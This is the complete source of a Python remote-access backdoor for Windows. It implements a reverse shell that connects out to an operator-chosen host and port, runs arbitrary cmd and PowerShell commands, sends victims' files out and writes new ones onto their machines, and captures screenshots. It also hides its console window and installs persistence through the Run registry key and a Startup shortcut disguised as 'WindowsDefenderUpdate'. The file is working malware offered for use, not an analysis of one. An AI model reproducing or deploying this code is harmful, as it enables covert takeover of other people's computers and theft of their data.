#!/usr/bin/env python3
"""
Windows Backdoor - Python Implementation
Full-featured reverse shell with persistence, file ops, and command execution.
"""

import socket
import subprocess
import os
import sys
import json
import base64
import threading
import time
import platform
import shutil
import winreg
import ctypes
from pathlib import Path
from typing import Optional, Dict, Any


class Backdoor:
    def __init__(self, host: str, port: int, reconnect_delay: int = 5):
        self.host = host
        self.port = port
        self.reconnect_delay = reconnect_delay
        self.socket: Optional[socket.socket] = None
        self.running = False
        self.current_dir = os.getcwd()
        self.persist_name = "WindowsDefenderUpdate"
        
    def connect(self) -> bool:
        try:
            self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.socket.settimeout(10)
            self.socket.connect((self.host, self.port))
            self.socket.settimeout(None)
            return True
        except Exception as e:
            self._log(f"Connection failed: {e}")
            return False
    
    def _log(self, msg: str):
        print(f"[BACKDOOR] {msg}", flush=True)
    
    def _send(self, data: Dict[str, Any]):
        try:
            payload = json.dumps(data).encode() + b"\n"
            self.socket.sendall(payload)
        except Exception as e:
            self._log(f"Send failed: {e}")
            raise
    
    def _recv(self) -> Optional[Dict[str, Any]]:
        try:
            buffer = b""
            while b"\n" not in buffer:
                chunk = self.socket.recv(4096)
                if not chunk:
                    return None
                buffer += chunk
            return json.loads(buffer.decode().strip())
        except json.JSONDecodeError:
            return None
        except Exception as e:
            self._log(f"Recv failed: {e}")
            raise
    
    def execute_command(self, cmd: str) -> Dict[str, Any]:
        try:
            if cmd.startswith("cd "):
                path = cmd[3:].strip()
                if path == "~":
                    path = str(Path.home())
                os.chdir(os.path.expandvars(os.path.expanduser(path)))
                self.current_dir = os.getcwd()
                return {"output": f"Changed directory to {self.current_dir}", "cwd": self.current_dir}
            
            if cmd in ("pwd", "cwd"):
                return {"output": self.current_dir, "cwd": self.current_dir}
            
            if cmd.startswith("download "):
                return self._handle_download(cmd[9:].strip())
            
            if cmd.startswith("upload "):
                return self._handle_upload(cmd[7:].strip())
            
            if cmd == "persist":
                return self._install_persistence()
            
            if cmd == "unpersist":
                return self._remove_persistence()
            
            if cmd == "sysinfo":
                return self._get_sysinfo()
            
            if cmd == "screenshot":
                return self._take_screenshot()
            
            if cmd.startswith("shell "):
                shell_cmd = cmd[6:].strip()
                return self._run_shell(shell_cmd)
            
            if cmd == "exit":
                self.running = False
                return {"output": "Exiting...", "exit": True}
            
            result = subprocess.run(
                cmd,
                shell=True,
                capture_output=True,
                text=True,
                cwd=self.current_dir,
                timeout=60
            )
            output = result.stdout
            if result.stderr:
                output += f"\n[STDERR]\n{result.stderr}"
            return {"output": output or "[No output]", "cwd": self.current_dir}
            
        except subprocess.TimeoutExpired:
            return {"output": "[Command timed out]", "cwd": self.current_dir}
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def _run_shell(self, cmd: str) -> Dict[str, Any]:
        try:
            result = subprocess.run(
                ["powershell.exe", "-Command", cmd],
                capture_output=True,
                text=True,
                cwd=self.current_dir,
                timeout=60
            )
            output = result.stdout
            if result.stderr:
                output += f"\n[STDERR]\n{result.stderr}"
            return {"output": output or "[No output]", "cwd": self.current_dir}
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def _handle_download(self, filepath: str) -> Dict[str, Any]:
        try:
            path = Path(filepath).resolve()
            if not path.exists() or not path.is_file():
                return {"output": f"[Error] File not found: {filepath}", "cwd": self.current_dir}
            
            with open(path, "rb") as f:
                data = base64.b64encode(f.read()).decode()
            
            return {
                "output": f"[Download] {filepath} ({path.stat().st_size} bytes)",
                "file": {"name": path.name, "data": data, "size": path.stat().st_size},
                "cwd": self.current_dir
            }
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def _handle_upload(self, args: str) -> Dict[str, Any]:
        try:
            parts = args.split(" ", 1)
            if len(parts) != 2:
                return {"output": "[Error] Usage: upload <destination> <base64_data>", "cwd": self.current_dir}
            
            dest, b64data = parts
            data = base64.b64decode(b64data)
            path = Path(dest).resolve()
            path.parent.mkdir(parents=True, exist_ok=True)
            
            with open(path, "wb") as f:
                f.write(data)
            
            return {"output": f"[Upload] Written {len(data)} bytes to {dest}", "cwd": self.current_dir}
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def _install_persistence(self) -> Dict[str, Any]:
        try:
            script_path = Path(sys.argv[0]).resolve()
            if script_path.suffix != ".exe":
                return {"output": "[Error] Persistence requires compiled executable", "cwd": self.current_dir}
            
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0,
                winreg.KEY_SET_VALUE
            )
            winreg.SetValueEx(key, self.persist_name, 0, winreg.REG_SZ, str(script_path))
            winreg.CloseKey(key)
            
            startup = Path(os.getenv("APPDATA")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup"
            startup.mkdir(parents=True, exist_ok=True)
            shortcut = startup / f"{self.persist_name}.lnk"
            
            import pythoncom
            from win32com.client import Dispatch
            shell = Dispatch("WScript.Shell")
            sc = shell.CreateShortCut(str(shortcut))
            sc.Targetpath = str(script_path)
            sc.WorkingDirectory = str(script_path.parent)
            sc.save()
            
            return {"output": "[Persistence] Installed via Run key and Startup folder", "cwd": self.current_dir}
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def _remove_persistence(self) -> Dict[str, Any]:
        try:
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run",
                0,
                winreg.KEY_SET_VALUE
            )
            winreg.DeleteValue(key, self.persist_name)
            winreg.CloseKey(key)
            
            shortcut = Path(os.getenv("APPDATA")) / "Microsoft" / "Windows" / "Start Menu" / "Programs" / "Startup" / f"{self.persist_name}.lnk"
            if shortcut.exists():
                shortcut.unlink()
            
            return {"output": "[Persistence] Removed", "cwd": self.current_dir}
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def _get_sysinfo(self) -> Dict[str, Any]:
        info = {
            "platform": platform.platform(),
            "system": platform.system(),
            "release": platform.release(),
            "version": platform.version(),
            "machine": platform.machine(),
            "processor": platform.processor(),
            "hostname": platform.node(),
            "username": os.getenv("USERNAME"),
            "cwd": self.current_dir,
            "pid": os.getpid(),
            "is_admin": ctypes.windll.shell32.IsUserAnAdmin() != 0,
            "python": sys.version.split()[0],
        }
        return {"output": json.dumps(info, indent=2), "cwd": self.current_dir}
    
    def _take_screenshot(self) -> Dict[str, Any]:
        try:
            from PIL import ImageGrab
            import io
            img = ImageGrab.grab(all_screens=True)
            buf = io.BytesIO()
            img.save(buf, format="PNG")
            data = base64.b64encode(buf.getvalue()).decode()
            return {
                "output": "[Screenshot] Captured",
                "file": {"name": "screenshot.png", "data": data, "size": len(data)},
                "cwd": self.current_dir
            }
        except ImportError:
            return {"output": "[Error] Pillow not installed", "cwd": self.current_dir}
        except Exception as e:
            return {"output": f"[Error] {e}", "cwd": self.current_dir}
    
    def hide_console(self):
        if hasattr(sys, "frozen"):
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    
    def run(self):
        self.running = True
        self.hide_console()
        
        while self.running:
            if not self.connect():
                time.sleep(self.reconnect_delay)
                continue
            
            self._log(f"Connected to {self.host}:{self.port}")
            self._send({"type": "init", "cwd": self.current_dir, "pid": os.getpid()})
            
            try:
                while self.running:
                    cmd_data = self._recv()
                    if cmd_data is None:
                        break
                    
                    cmd = cmd_data.get("cmd", "").strip()
                    if not cmd:
                        continue
                    
                    result = self.execute_command(cmd)
                    self._send({"type": "result", **result})
                    
                    if result.get("exit"):
                        break
                        
            except Exception as e:
                self._log(f"Connection error: {e}")
            finally:
                try:
                    self.socket.close()
                except:
                    pass
                self.socket = None
            
            if self.running:
                time.sleep(self.reconnect_delay)


def main():
    if len(sys.argv) != 3:
        print(f"Usage: {sys.argv[0]} <host> <port>")
        sys.exit(1)
    
    host = sys.argv[1]
    port = int(sys.argv[2])
    
    backdoor = Backdoor(host, port)
    backdoor.run()


if __name__ == "__main__":
    main()